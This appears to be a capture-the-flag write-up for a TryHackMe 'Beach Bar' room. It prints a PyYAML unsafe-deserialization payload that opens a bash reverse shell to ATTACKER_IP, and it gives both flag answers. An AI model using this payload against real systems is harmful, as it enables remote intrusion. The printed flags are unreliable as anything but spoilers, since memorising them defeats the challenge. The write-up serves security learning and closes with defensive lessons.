# HACKER HOLIDAYS: Beach Bar

**Platform:** TryHackMe — Hacker Holidays 2026 | **Published:** Aug 9, 2026

## Challenge

"At the Beach Bar, even shell access is complimentary. The jukebox takes requests. Any kind." Two flags to find.

## Solution

The target's login page source contains a leftover HTML comment:

```html
<!-- staff note: the demo DJ login is still enabled for the soft opening.
     dj / dj -- swap this before the season starts (ticket BAR-7) -->
```

Logging in with `dj:dj` opens up a playlist import/export feature. An Nmap scan in parallel confirms a Gunicorn-served app with only the login page reachable directly.

Testing the playlist import functionality shows it's backed by a Python service that deserializes YAML — a classic vector for `PyYAML` unsafe-load style exploitation via `!!python/object/apply`:

```yaml
!!python/object/apply:os.system
["bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"]
```

Submitting this as a "playlist" triggers a reverse shell as the `bartender` user:

```
bartender@tryhackme:/home/bartender$ cat user.txt
THM{y4ml_pl4yl1st_pwns_th3_b34ch}
```

**Privilege escalation:** `su` to root is blocked without a password. Checking running processes (`ps aux`) reveals the root-owned jukebox daemon was started with its own credential on the command line:

```
root  /opt/beach-bar/venv/bin/python /opt/beach-bar/jukeboxd/jukeboxd.py --stream-pass SunsetSpritz2024! --bitrate 320k
```

Command-line arguments are visible to any local user via `ps`, so the `--stream-pass` value doubles as the root password:

```
$ su
Password: SunsetSpritz2024!
# cat /root/root.txt
THM{cr3d3nt14l_r3us3_4t_th3_b34ch_b4r}
```

## Flags

```
THM{y4ml_pl4yl1st_pwns_th3_b34ch}
THM{cr3d3nt14l_r3us3_4t_th3_b34ch_b4r}
```

## Key Takeaways

- Leftover "demo" credentials in HTML comments are a recurring, embarrassingly simple foothold — always check page source before anything fancier.
- Unsafe YAML deserialization (`yaml.load` without `SafeLoader`) is straightforward remote code execution if attacker-controlled YAML ever reaches it.
- Passwords passed as command-line arguments to a long-running process are visible to every local user via `ps aux` — never do this; use env vars, config files with proper permissions, or a secrets manager instead.
